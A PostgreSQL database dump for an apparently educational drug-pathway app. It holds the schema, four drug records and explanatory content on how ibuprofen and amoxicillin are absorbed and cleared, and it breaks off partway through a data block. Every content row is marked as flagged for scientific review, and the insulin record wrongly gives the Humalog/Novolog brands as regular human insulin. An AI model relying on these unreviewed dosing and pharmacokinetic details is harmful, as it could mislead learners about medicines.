--
-- PostgreSQL database dump
--

\restrict A40HvqcGawW4ZzMcSbSRCvdqIWWhUT1kJsmXbMaJJQakswElWipbPwL6pBVLBuq

-- Dumped from database version 16.14
-- Dumped by pg_dump version 16.14

SET statement_timeout = 0;
SET lock_timeout = 0;
SET idle_in_transaction_session_timeout = 0;
SET client_encoding = 'UTF8';
SET standard_conforming_strings = on;
SELECT pg_catalog.set_config('search_path', '', false);
SET check_function_bodies = false;
SET xmloption = content;
SET client_min_messages = warning;
SET row_security = off;

ALTER TABLE IF EXISTS ONLY public.user_progress DROP CONSTRAINT IF EXISTS user_progress_drug_id_fkey;
ALTER TABLE IF EXISTS ONLY public.quizzes DROP CONSTRAINT IF EXISTS quizzes_drug_id_fkey;
ALTER TABLE IF EXISTS ONLY public.quiz_questions DROP CONSTRAINT IF EXISTS quiz_questions_quiz_id_fkey;
ALTER TABLE IF EXISTS ONLY public.quiz_options DROP CONSTRAINT IF EXISTS quiz_options_question_id_fkey;
ALTER TABLE IF EXISTS ONLY public.quiz_attempts DROP CONSTRAINT IF EXISTS quiz_attempts_quiz_id_fkey;
ALTER TABLE IF EXISTS ONLY public.quiz_attempt_answers DROP CONSTRAINT IF EXISTS quiz_attempt_answers_attempt_id_fkey;
ALTER TABLE IF EXISTS ONLY public.pathways DROP CONSTRAINT IF EXISTS pathways_drug_id_fkey;
ALTER TABLE IF EXISTS ONLY public.pathway_variations DROP CONSTRAINT IF EXISTS pathway_variations_pathway_id_fkey;
ALTER TABLE IF EXISTS ONLY public.pathway_nodes DROP CONSTRAINT IF EXISTS pathway_nodes_pathway_id_fkey;
ALTER TABLE IF EXISTS ONLY public.node_variations DROP CONSTRAINT IF EXISTS node_variations_node_id_fkey;
ALTER TABLE IF EXISTS ONLY public.node_content DROP CONSTRAINT IF EXISTS node_content_node_id_fkey;
ALTER TABLE IF EXISTS ONLY public.pathway_edges DROP CONSTRAINT IF EXISTS fk_pathway_edges_to_node;
ALTER TABLE IF EXISTS ONLY public.pathway_edges DROP CONSTRAINT IF EXISTS fk_pathway_edges_pathway;
ALTER TABLE IF EXISTS ONLY public.pathway_edges DROP CONSTRAINT IF EXISTS fk_pathway_edges_from_node;
ALTER TABLE IF EXISTS ONLY public.quiz_attempt_answers DROP CONSTRAINT IF EXISTS fk_attempt_answers_question_option;
DROP TRIGGER IF EXISTS trg_users_updated_at ON public.users;
DROP TRIGGER IF EXISTS trg_user_progress_updated_at ON public.user_progress;
DROP TRIGGER IF EXISTS trg_quizzes_updated_at ON public.quizzes;
DROP TRIGGER IF EXISTS trg_quiz_questions_updated_at ON public.quiz_questions;
DROP TRIGGER IF EXISTS trg_quiz_options_updated_at ON public.quiz_options;
DROP TRIGGER IF EXISTS trg_pathways_updated_at ON public.pathways;
DROP TRIGGER IF EXISTS trg_pathway_variations_updated_at ON public.pathway_variations;
DROP TRIGGER IF EXISTS trg_pathway_nodes_updated_at ON public.pathway_nodes;
DROP TRIGGER IF EXISTS trg_pathway_edges_updated_at ON public.pathway_edges;
DROP TRIGGER IF EXISTS trg_node_variations_updated_at ON public.node_variations;
DROP TRIGGER IF EXISTS trg_node_content_updated_at ON public.node_content;
DROP TRIGGER IF EXISTS trg_drugs_updated_at ON public.drugs;
DROP INDEX IF EXISTS public.idx_users_google_id;
DROP INDEX IF EXISTS public.idx_users_email;
DROP INDEX IF EXISTS public.idx_user_progress_user;
DROP INDEX IF EXISTS public.idx_quiz_attempts_user;
DROP INDEX IF EXISTS public.idx_quiz_attempts_quiz;
DROP INDEX IF EXISTS public.idx_quiz_attempt_answers_attempt;
DROP INDEX IF EXISTS public.idx_pathway_edges_incoming;
ALTER TABLE IF EXISTS ONLY public.users DROP CONSTRAINT IF EXISTS users_pkey;
ALTER TABLE IF EXISTS ONLY public.users DROP CONSTRAINT IF EXISTS users_google_id_key;
ALTER TABLE IF EXISTS ONLY public.users DROP CONSTRAINT IF EXISTS users_email_key;
ALTER TABLE IF EXISTS ONLY public.user_progress DROP CONSTRAINT IF EXISTS user_progress_pkey;
ALTER TABLE IF EXISTS ONLY public.user_progress DROP CONSTRAINT IF EXISTS uq_user_progress_user_drug;
ALTER TABLE IF EXISTS ONLY public.quizzes DROP CONSTRAINT IF EXISTS uq_quizzes_drug;
ALTER TABLE IF EXISTS ONLY public.quiz_questions DROP CONSTRAINT IF EXISTS uq_quiz_questions_quiz_id_id;
ALTER TABLE IF EXISTS ONLY public.quiz_questions DROP CONSTRAINT IF EXISTS uq_quiz_questions_order;
ALTER TABLE IF EXISTS ONLY public.quiz_options DROP CONSTRAINT IF EXISTS uq_quiz_options_question_id_id;
ALTER TABLE IF EXISTS ONLY public.pathways DROP CONSTRAINT IF EXISTS uq_pathways_drug_name;
ALTER TABLE IF EXISTS ONLY public.pathway_variations DROP CONSTRAINT IF EXISTS uq_pathway_variations_pathway_condition;
ALTER TABLE IF EXISTS ONLY public.pathway_nodes DROP CONSTRAINT IF EXISTS uq_pathway_nodes_pathway_id_id;
ALTER TABLE IF EXISTS ONLY public.pathway_nodes DROP CONSTRAINT IF EXISTS uq_pathway_nodes_order;
ALTER TABLE IF EXISTS ONLY public.pathway_edges DROP CONSTRAINT IF EXISTS uq_pathway_edges_unique_directed;
ALTER TABLE IF EXISTS ONLY public.node_variations DROP CONSTRAINT IF EXISTS uq_node_variations_node_condition;
ALTER TABLE IF EXISTS ONLY public.system_metadata DROP CONSTRAINT IF EXISTS system_metadata_pkey;
ALTER TABLE IF EXISTS ONLY public.schema_migrations DROP CONSTRAINT IF EXISTS schema_migrations_pkey;
ALTER TABLE IF EXISTS ONLY public.schema_migrations DROP CONSTRAINT IF EXISTS schema_migrations_name_key;
ALTER TABLE IF EXISTS ONLY public.quizzes DROP CONSTRAINT IF EXISTS quizzes_pkey;
ALTER TABLE IF EXISTS ONLY public.quiz_questions DROP CONSTRAINT IF EXISTS quiz_questions_pkey;
ALTER TABLE IF EXISTS ONLY public.quiz_options DROP CONSTRAINT IF EXISTS quiz_options_pkey;
ALTER TABLE IF EXISTS ONLY public.quiz_attempts DROP CONSTRAINT IF EXISTS quiz_attempts_pkey;
ALTER TABLE IF EXISTS ONLY public.quiz_attempt_answers DROP CONSTRAINT IF EXISTS quiz_attempt_answers_pkey;
ALTER TABLE IF EXISTS ONLY public.pathways DROP CONSTRAINT IF EXISTS pathways_pkey;
ALTER TABLE IF EXISTS ONLY public.pathway_variations DROP CONSTRAINT IF EXISTS pathway_variations_pkey;
ALTER TABLE IF EXISTS ONLY public.pathway_nodes DROP CONSTRAINT IF EXISTS pathway_nodes_pkey;
ALTER TABLE IF EXISTS ONLY public.pathway_edges DROP CONSTRAINT IF EXISTS pathway_edges_pkey;
ALTER TABLE IF EXISTS ONLY public.node_variations DROP CONSTRAINT IF EXISTS node_variations_pkey;
ALTER TABLE IF EXISTS ONLY public.node_content DROP CONSTRAINT IF EXISTS node_content_pkey;
ALTER TABLE IF EXISTS ONLY public.node_content DROP CONSTRAINT IF EXISTS node_content_node_id_key;
ALTER TABLE IF EXISTS ONLY public.drugs DROP CONSTRAINT IF EXISTS drugs_pkey;
ALTER TABLE IF EXISTS ONLY public.drugs DROP CONSTRAINT IF EXISTS drugs_name_key;
ALTER TABLE IF EXISTS public.schema_migrations ALTER COLUMN id DROP DEFAULT;
DROP TABLE IF EXISTS public.users;
DROP TABLE IF EXISTS public.user_progress;
DROP TABLE IF EXISTS public.system_metadata;
DROP SEQUENCE IF EXISTS public.schema_migrations_id_seq;
DROP TABLE IF EXISTS public.schema_migrations;
DROP TABLE IF EXISTS public.quizzes;
DROP TABLE IF EXISTS public.quiz_questions;
DROP TABLE IF EXISTS public.quiz_options;
DROP TABLE IF EXISTS public.quiz_attempts;
DROP TABLE IF EXISTS public.quiz_attempt_answers;
DROP TABLE IF EXISTS public.pathways;
DROP TABLE IF EXISTS public.pathway_variations;
DROP TABLE IF EXISTS public.pathway_nodes;
DROP TABLE IF EXISTS public.pathway_edges;
DROP TABLE IF EXISTS public.node_variations;
DROP TABLE IF EXISTS public.node_content;
DROP TABLE IF EXISTS public.drugs;
DROP FUNCTION IF EXISTS public.set_updated_at_timestamp();
--
-- Name: set_updated_at_timestamp(); Type: FUNCTION; Schema: public; Owner: -
--

CREATE FUNCTION public.set_updated_at_timestamp() RETURNS trigger
    LANGUAGE plpgsql
    AS $$
BEGIN
    NEW.updated_at = clock_timestamp();
    RETURN NEW;
END;
$$;


SET default_tablespace = '';

SET default_table_access_method = heap;

--
-- Name: drugs; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.drugs (
    id character varying(64) NOT NULL,
    name character varying(128) NOT NULL,
    brand_name character varying(128),
    category character varying(128) NOT NULL,
    description text NOT NULL,
    molecular_formula character varying(64),
    half_life_hours numeric(6,2),
    bioavailability_pct numeric(5,2),
    cmax_ug_ml numeric(6,2),
    tmax_hours numeric(6,2),
    form character varying(64),
    dosage character varying(64),
    indication text,
    route character varying(64) DEFAULT 'Oral Route'::character varying NOT NULL,
    image_url text,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT drugs_bioavailability_pct_check CHECK (((bioavailability_pct IS NULL) OR ((bioavailability_pct >= (0)::numeric) AND (bioavailability_pct <= (100)::numeric)))),
    CONSTRAINT drugs_cmax_ug_ml_check CHECK (((cmax_ug_ml IS NULL) OR (cmax_ug_ml >= (0)::numeric))),
    CONSTRAINT drugs_half_life_hours_check CHECK (((half_life_hours IS NULL) OR (half_life_hours >= (0)::numeric))),
    CONSTRAINT drugs_tmax_hours_check CHECK (((tmax_hours IS NULL) OR (tmax_hours >= (0)::numeric)))
);


--
-- Name: node_content; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.node_content (
    id character varying(64) NOT NULL,
    node_id character varying(64) NOT NULL,
    general_description text NOT NULL,
    physiological_role text NOT NULL,
    key_cellular_mechanisms text[] DEFAULT '{}'::text[] NOT NULL,
    micro_environment_ph numeric(4,2),
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    key_takeaway text,
    defined_terms jsonb DEFAULT '[]'::jsonb,
    references_list text[] DEFAULT '{}'::text[],
    review_status character varying(64) DEFAULT 'FLAGGED_FOR_SCIENTIFIC_REVIEW'::character varying,
    CONSTRAINT node_content_micro_environment_ph_check CHECK (((micro_environment_ph IS NULL) OR ((micro_environment_ph >= (0)::numeric) AND (micro_environment_ph <= (14)::numeric))))
);


--
-- Name: node_variations; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.node_variations (
    id character varying(64) NOT NULL,
    node_id character varying(64) NOT NULL,
    condition character varying(32) NOT NULL,
    transit_time_modifier_pct numeric(6,2) DEFAULT 0 NOT NULL,
    absorption_modifier_pct numeric(6,2) DEFAULT 0 NOT NULL,
    clinical_observation text NOT NULL,
    notes text,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT chk_node_variations_condition CHECK (((condition)::text = ANY ((ARRAY['BEFORE_FOOD'::character varying, 'AFTER_FOOD'::character varying])::text[]))),
    CONSTRAINT chk_transit_modifier_range CHECK ((transit_time_modifier_pct >= ('-100'::integer)::numeric))
);


--
-- Name: pathway_edges; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.pathway_edges (
    id character varying(64) NOT NULL,
    pathway_id character varying(64) NOT NULL,
    from_node_id character varying(64) NOT NULL,
    to_node_id character varying(64) NOT NULL,
    transition_description text,
    transition_duration_minutes numeric(8,2),
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT chk_pathway_edges_no_self_loops CHECK (((from_node_id)::text <> (to_node_id)::text)),
    CONSTRAINT pathway_edges_transition_duration_minutes_check CHECK (((transition_duration_minutes IS NULL) OR (transition_duration_minutes >= (0)::numeric)))
);


--
-- Name: pathway_nodes; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.pathway_nodes (
    id character varying(64) NOT NULL,
    pathway_id character varying(64) NOT NULL,
    node_order integer NOT NULL,
    name character varying(128) NOT NULL,
    anatomical_location character varying(128) NOT NULL,
    organ_system character varying(128) NOT NULL,
    estimated_time_minutes numeric(8,2) DEFAULT 0 NOT NULL,
    camera_focus_x numeric(8,3),
    camera_focus_y numeric(8,3),
    camera_focus_z numeric(8,3),
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT pathway_nodes_estimated_time_minutes_check CHECK ((estimated_time_minutes >= (0)::numeric)),
    CONSTRAINT pathway_nodes_node_order_check CHECK ((node_order > 0))
);


--
-- Name: pathway_variations; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.pathway_variations (
    id character varying(64) NOT NULL,
    pathway_id character varying(64) NOT NULL,
    condition character varying(32) NOT NULL,
    name character varying(128) NOT NULL,
    description text,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT chk_pathway_variations_condition CHECK (((condition)::text = ANY ((ARRAY['BEFORE_FOOD'::character varying, 'AFTER_FOOD'::character varying])::text[])))
);


--
-- Name: pathways; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.pathways (
    id character varying(64) NOT NULL,
    drug_id character varying(64) NOT NULL,
    name character varying(128) NOT NULL,
    description text,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL
);


--
-- Name: quiz_attempt_answers; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.quiz_attempt_answers (
    id character varying(64) NOT NULL,
    attempt_id character varying(64) NOT NULL,
    question_id character varying(64) NOT NULL,
    selected_option_id character varying(64) NOT NULL,
    is_correct boolean NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL
);


--
-- Name: quiz_attempts; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.quiz_attempts (
    id character varying(64) NOT NULL,
    quiz_id character varying(64) NOT NULL,
    user_id character varying(64),
    score numeric(5,2) NOT NULL,
    total_questions integer NOT NULL,
    correct_answers integer NOT NULL,
    passed boolean NOT NULL,
    completed_at timestamp with time zone DEFAULT now() NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT quiz_attempts_correct_answers_check CHECK ((correct_answers >= 0)),
    CONSTRAINT quiz_attempts_score_check CHECK (((score >= (0)::numeric) AND (score <= (100)::numeric))),
    CONSTRAINT quiz_attempts_total_questions_check CHECK ((total_questions > 0))
);


--
-- Name: quiz_options; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.quiz_options (
    id character varying(64) NOT NULL,
    question_id character varying(64) NOT NULL,
    option_text text NOT NULL,
    is_correct boolean DEFAULT false NOT NULL,
    explanation text,
    needs_scientific_review boolean DEFAULT true NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL
);


--
-- Name: quiz_questions; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.quiz_questions (
    id character varying(64) NOT NULL,
    quiz_id character varying(64) NOT NULL,
    question_order integer NOT NULL,
    question_text text NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT quiz_questions_question_order_check CHECK ((question_order > 0))
);


--
-- Name: quizzes; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.quizzes (
    id character varying(64) NOT NULL,
    drug_id character varying(64) NOT NULL,
    title character varying(255) NOT NULL,
    description text,
    pass_percentage numeric(5,2) DEFAULT 70.00 NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT quizzes_pass_percentage_check CHECK (((pass_percentage >= (0)::numeric) AND (pass_percentage <= (100)::numeric)))
);


--
-- Name: schema_migrations; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.schema_migrations (
    id integer NOT NULL,
    name character varying(255) NOT NULL,
    checksum character varying(64) NOT NULL,
    applied_at timestamp with time zone DEFAULT now() NOT NULL
);


--
-- Name: schema_migrations_id_seq; Type: SEQUENCE; Schema: public; Owner: -
--

CREATE SEQUENCE public.schema_migrations_id_seq
    AS integer
    START WITH 1
    INCREMENT BY 1
    NO MINVALUE
    NO MAXVALUE
    CACHE 1;


--
-- Name: schema_migrations_id_seq; Type: SEQUENCE OWNED BY; Schema: public; Owner: -
--

ALTER SEQUENCE public.schema_migrations_id_seq OWNED BY public.schema_migrations.id;


--
-- Name: system_metadata; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.system_metadata (
    key character varying(64) NOT NULL,
    value text NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL
);


--
-- Name: user_progress; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.user_progress (
    id character varying(64) NOT NULL,
    user_id character varying(64) NOT NULL,
    drug_id character varying(64) NOT NULL,
    completed_nodes text[] DEFAULT '{}'::text[] NOT NULL,
    quiz_score numeric(5,2),
    quiz_completed boolean DEFAULT false NOT NULL,
    last_accessed timestamp with time zone DEFAULT now() NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    CONSTRAINT user_progress_quiz_score_check CHECK (((quiz_score IS NULL) OR ((quiz_score >= (0)::numeric) AND (quiz_score <= (100)::numeric))))
);


--
-- Name: users; Type: TABLE; Schema: public; Owner: -
--

CREATE TABLE public.users (
    id character varying(64) NOT NULL,
    google_id character varying(255),
    email character varying(255) NOT NULL,
    name character varying(255),
    avatar_url text,
    role character varying(32) DEFAULT 'learner'::character varying NOT NULL,
    created_at timestamp with time zone DEFAULT now() NOT NULL,
    updated_at timestamp with time zone DEFAULT now() NOT NULL,
    password_hash character varying(255),
    CONSTRAINT users_role_check CHECK (((role)::text = ANY ((ARRAY['learner'::character varying, 'educator'::character varying, 'admin'::character varying])::text[])))
);


--
-- Name: schema_migrations id; Type: DEFAULT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.schema_migrations ALTER COLUMN id SET DEFAULT nextval('public.schema_migrations_id_seq'::regclass);


--
-- Data for Name: drugs; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.drugs (id, name, brand_name, category, description, molecular_formula, half_life_hours, bioavailability_pct, cmax_ug_ml, tmax_hours, form, dosage, indication, route, image_url, created_at, updated_at) FROM stdin;
drug-ibuprofen-001	Ibuprofen	Advil / Motrin (400 mg tablet)	NSAID (Non-Steroidal Anti-Inflammatory Drug)	Reversible competitive inhibitor of cyclooxygenase enzymes (COX-1 and COX-2), reducing prostaglandin synthesis to deliver targeted relief from pain, inflammation, and fever.	C13H18O2	2.00	88.00	25.00	0.75	Tablets	400 mg Tablet	Used for pain, inflammation and fever relief.	Oral Route	/assets/drugs/ibuprofen.jpg	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.08059+05:30
drug-amoxicillin-002	Amoxicillin	Amoxil (500 mg capsule)	Beta-Lactam Antibiotic (Penicillin Derivative)	Inhibits bacterial cell wall synthesis by binding to penicillin-binding proteins (PBPs), leading to autolysis and destruction of susceptible Gram-positive and Gram-negative pathogens.	C16H19N3O5S	1.00	75.00	8.50	1.25	Capsules	500 mg Capsule	Used to treat bacterial infections.	Oral Route	/assets/drugs/amoxicillin.jpg	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.081978+05:30
drug-ambroxol-003	Ambroxol Syrup	Mucosolvan (15 mg / 5 ml)	Mucolytic Secretolytic Agent	Decreases mucus viscosity, stimulates surfactant synthesis by alveolar type II pneumocytes, and enhances ciliary clearance in acute and chronic bronchopulmonary conditions.	C13H18Br2N2O	10.00	79.00	12.00	2.00	Syrups	15 mg / 5 ml	Used to relieve cough with mucus by loosening phlegm.	Oral Route	/assets/drugs/ambroxol.jpg	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.08274+05:30
drug-insulin-004	Insulin	Humalog / Novolog (Regular Human Insulin)	Peptide Hormone (Antidiabetic Agent)	Binds to insulin tyrosine kinase receptors, triggering GLUT-4 translocation to promote cellular glucose uptake into skeletal muscle and adipose tissue while suppressing hepatic glucose production.	C257H383N65O77S6	0.10	100.00	4.50	0.50	Injections	Injection	Used to manage blood sugar levels in diabetes.	Injection Route	/assets/drugs/insulin.jpg	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.083809+05:30
\.


--
-- Data for Name: node_content; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.node_content (id, node_id, general_description, physiological_role, key_cellular_mechanisms, micro_environment_ph, created_at, updated_at, key_takeaway, defined_terms, references_list, review_status) FROM stdin;
content-stomach	node-stomach	In the stomach, strong gastric acid breaks apart the tablet outer binders, turning it into tiny particles. Because ibuprofen is a weak acid itself, it does not dissolve easily in stomach fluid, protecting the stomach lining temporarily while preparing the medicine to enter the intestine.	Strong hydrochloric acid (pH 1.5–2.0) breaks down tablet excipients. Because ibuprofen has a pKa of approximately 4.4, it remains largely non-ionized and insoluble in gastric juice. Gastric motility and pyloric emptying govern the transit rate into the duodenum, acting as the primary physiological regulator of how quickly pain relief begins.	{"Gastric parietal cells secrete hydrochloric acid via H+/K+ ATPase pumps, establishing a low pH of 1.5–2.0.","At pH 1.8, over 99% of ibuprofen molecules exist in their non-ionized, lipophilic form, limiting gastric fluid dissolution."}	1.80	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.11534+05:30	Stomach acid breaks the tablet into small particles, but the medicine does not dissolve significantly until it reaches the intestine.	[{"term": "pKa", "definition": "The pH level at which exactly half of a drug is ionized (electrically charged) and half is non-ionized (neutral). For weak acids like ibuprofen, lower pH means less ionization."}, {"term": "Gastric Emptying", "definition": "The rate at which the muscular stomach pumps digested liquid and medicine particles through the pyloric valve into the small intestine."}]	{"Davies NM. Clinical Pharmacokinetics of Ibuprofen. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948","FDA NDA 017463 (Motrin Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-liver	node-liver	Blood from the gut carries the medicine directly to the liver. Here, specialized liver enzymes convert inactive shapes of ibuprofen molecules into the active pain-fighting shape, while filtering out about 15% before sending the rest to your body.	First-pass hepatic metabolism. Cytochrome P450 enzymes (predominantly CYP2C9, with secondary CYP2C8) oxidize ~15% of the absorbed dose into inactive hydroxy- and carboxy-ibuprofen. In addition, hepatic 2-arylpropionyl-CoA epimerase unidirectionally converts roughly 53% to 65% of the inactive (R)-enantiomer into the pharmacologically active (S)-enantiomer.	{"Chiral Inversion: Inactive (R)-ibuprofen is converted to (R)-ibuprofenyl-CoA, epimerized to (S)-ibuprofenyl-CoA, and hydrolyzed to active (S)-ibuprofen.","Phase I Oxidation: Microsomal CYP2C9 enzymes oxidize the alkyl side chains to form 2-hydroxyibuprofen and 2-carboxyibuprofen."}	7.20	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.117189+05:30	The liver acts as a chemical conversion center, flipping inactive drug shapes into the active pain-relieving form.	[{"term": "Chiral Inversion", "definition": "A biological process in which the body converts a mirror-image molecule (an inactive stereoisomer) into its active therapeutic counterpart."}, {"term": "CYP2C9", "definition": "A major liver enzyme of the Cytochrome P450 family responsible for breaking down NSAIDs and blood thinners."}, {"term": "First-Pass Metabolism", "definition": "The initial filtering and chemical breakdown of an orally absorbed drug in the liver before it ever circulates to the rest of the body."}]	{"Hao H, Wang G, Sun J. Enantioselective pharmacokinetics of ibuprofen and its chiral inversion. Curr Drug Metab. 2005;6(3):215-226. PMID: 15975052. DOI: 10.2174/1367556054064977","Davies NM. Clinical Pharmacokinetics of Ibuprofen. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948"}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-target-sites	node-target-sites	Free ibuprofen leaves blood vessels and enters painful, injured areas. It turns off the body’s pain alarm switches (called COX enzymes), stopping the production of chemicals that cause throbbing pain, swelling, and fever.	Free ibuprofen diffuses into inflamed peripheral synovial fluid and muscular tissues. It enters the catalytic hydrophobic channel of cyclooxygenase-1 (COX-1) and cyclooxygenase-2 (COX-2) enzymes. By competing with arachidonic acid, it blocks prostaglandin H2 (PGH2) synthesis, suppressing downstream prostaglandin E2 (PGE2) to relieve pain and reset hypothalamic fever centers.	{"Competitive reversible binding within the COX catalytic pocket blocks the binding of arachidonic acid.","Reduction of PGE2 production lowers the sensitivity of peripheral pain nerve endings (nociceptors) to mechanical and chemical stimulation."}	7.10	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.118222+05:30	Ibuprofen stops pain and reduces fever by blocking the COX enzymes that manufacture inflammatory prostaglandins.	[{"term": "Cyclooxygenase (COX-1 and COX-2)", "definition": "Enzymes that manufacture prostaglandins. COX-1 maintains stomach protection and kidney blood flow, while COX-2 is triggered during injury and inflammation."}, {"term": "Prostaglandins", "definition": "Hormone-like chemical messengers produced at injury sites that trigger inflammation, swelling, pain sensations, and fever."}, {"term": "Nociceptors", "definition": "Sensory nerve receptors that detect tissue damage and send pain signals to the spinal cord and brain."}]	{"Davies NM. Clinical Pharmacokinetics of Ibuprofen. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948","Goodman & Gilman’s The Pharmacological Basis of Therapeutics (14th Ed, Chapter 34: Nonsteroidal Anti-Inflammatory Drugs)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-kidneys	node-kidneys	After the medicine has finished its job, the kidneys filter the broken-down pieces out of your blood and wash them away in your urine within 24 hours.	Hydrophilic Phase I (hydroxy- and carboxy-ibuprofen) and Phase II glucuronide conjugates are filtered at the renal glomerulus. Over 95% of the administered dose is excreted into the urine within 24 hours of ingestion, with less than 1% excreted as unchanged active ibuprofen.	{"Glomerular filtration: Water-soluble metabolites pass across the renal filtration barrier into Bowman’s capsule.","Absence of tubular reabsorption: Polar carboxylate and glucuronide metabolites remain trapped in the tubular lumen for urinary excretion."}	6.00	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.118704+05:30	The kidneys filter out metabolized ibuprofen, safely excreting more than 95% of the dose in urine within 24 hours.	[{"term": "Glomerular Filtration", "definition": "The initial filtering process in the kidneys where water and dissolved waste particles are strained out of blood capillaries into kidney tubules."}, {"term": "Glucuronide Conjugate", "definition": "A drug molecule bound to glucuronic acid by the liver, making it highly water-soluble so the kidneys can excrete it rapidly."}]	{"Davies NM. Clinical Pharmacokinetics of Ibuprofen. Clin Pharmacokinet. 1998;34(2):101-154. PMID: 9512948","FDA NDA 017463 (Motrin Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-stomach	node-amox-stomach	Inside the stomach, warm acid quickly dissolves the capsule shell, spilling out the antibiotic powder. Unlike older penicillins, amoxicillin has a built-in chemical shield that lets it survive strong stomach acid completely unharmed.	Warmth and gastric juice (pH 1.8) dissolve the gelatin capsule within 5 to 10 minutes, dispersing amoxicillin trihydrate powder into solution. Unlike natural penicillin G, amoxicillin has an electron-withdrawing alpha-amino side chain that prevents acid-catalyzed ring opening, preserving >90% intact antibiotic for intestinal transit.	{"Capsule dissolution: Hydration of gelatin bonds in gastric fluid causes the capsule walls to rupture and release powder.","Chemical acid stability: Protonation of the amino group (-NH3+) reduces electron density on adjacent carbonyl carbons, preventing destructive acid cleavage of the beta-lactam ring."}	1.80	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.119766+05:30	Amoxicillin is acid-resistant, surviving harsh stomach acid without breaking down so it can reach the intestine at full strength.	[{"term": "Beta-Lactam Ring", "definition": "The four-sided chemical ring at the heart of penicillin antibiotics that binds to bacteria and prevents them from building cell walls."}, {"term": "Acid Hydrolysis", "definition": "The chemical breakdown of a compound caused by exposure to strong acid in water solutions."}]	{"Rolinson GN. A review of the microbiology and pharmacokinetics of ampicillin and amoxicillin. J Chemother. 1990;2(3):147-157. PMID: 2197415. DOI: 10.1080/1120009x.1990.11739014","FDA NDA 050542 (Amoxil Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
content-amox-intestine	node-amox-small-intestine	In the small intestine, specialized microscopic transport pumps recognize amoxicillin like a food nutrient and actively pull it across the gut wall into your blood, absorbing about 75% to 80% of the dose.	Primary site of absorption. Amoxicillin is transported across the apical brush border membrane of duodenal and jejunal enterocytes primarily via the proton-coupled oligopeptide transporter 1 (PEPT1 / SLC15A1) in symport with H+ ions, along with passive transcellular diffusion. At clinical doses (250–500 mg), it achieves a high oral bioavailability of ~75% to 80%.	{"Active PEPT1 transport: The PEPT1 carrier recognizes the amino-acid-like structure of amoxicillin, transporting it across enterocyte membranes using a proton gradient.","Basolateral exit: Unbound drug exits the enterocyte basolateral membrane via facilitated diffusion into mesenteric portal venules."}	6.50	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.120264+05:30	Nutrient pumps in the intestinal wall actively transport amoxicillin into the blood, achieving 75% to 80% absorption.	[{"term": "PEPT1 (SLC15A1)", "definition": "A specialized transport pump in intestinal cells that normally absorbs small protein fragments (peptides). Amoxicillin mimics a natural peptide, tricking PEPT1 into carrying it into the blood."}, {"term": "Carrier-Mediated Transport", "definition": "The movement of substances across a cell membrane with the assistance of specialized protein pumps or transporters."}]	{"Westphal JF et al. Amoxicillin intestinal absorption in humans. Clin Pharmacokinet. 1991;21(3):181-192. PMID: 1884568. DOI: 10.2165/00003088-199121030-00004","FDA NDA 050542 (Amoxil Labeling)."}	FLAGGED_FOR_SCIENTIFIC_REVIEW
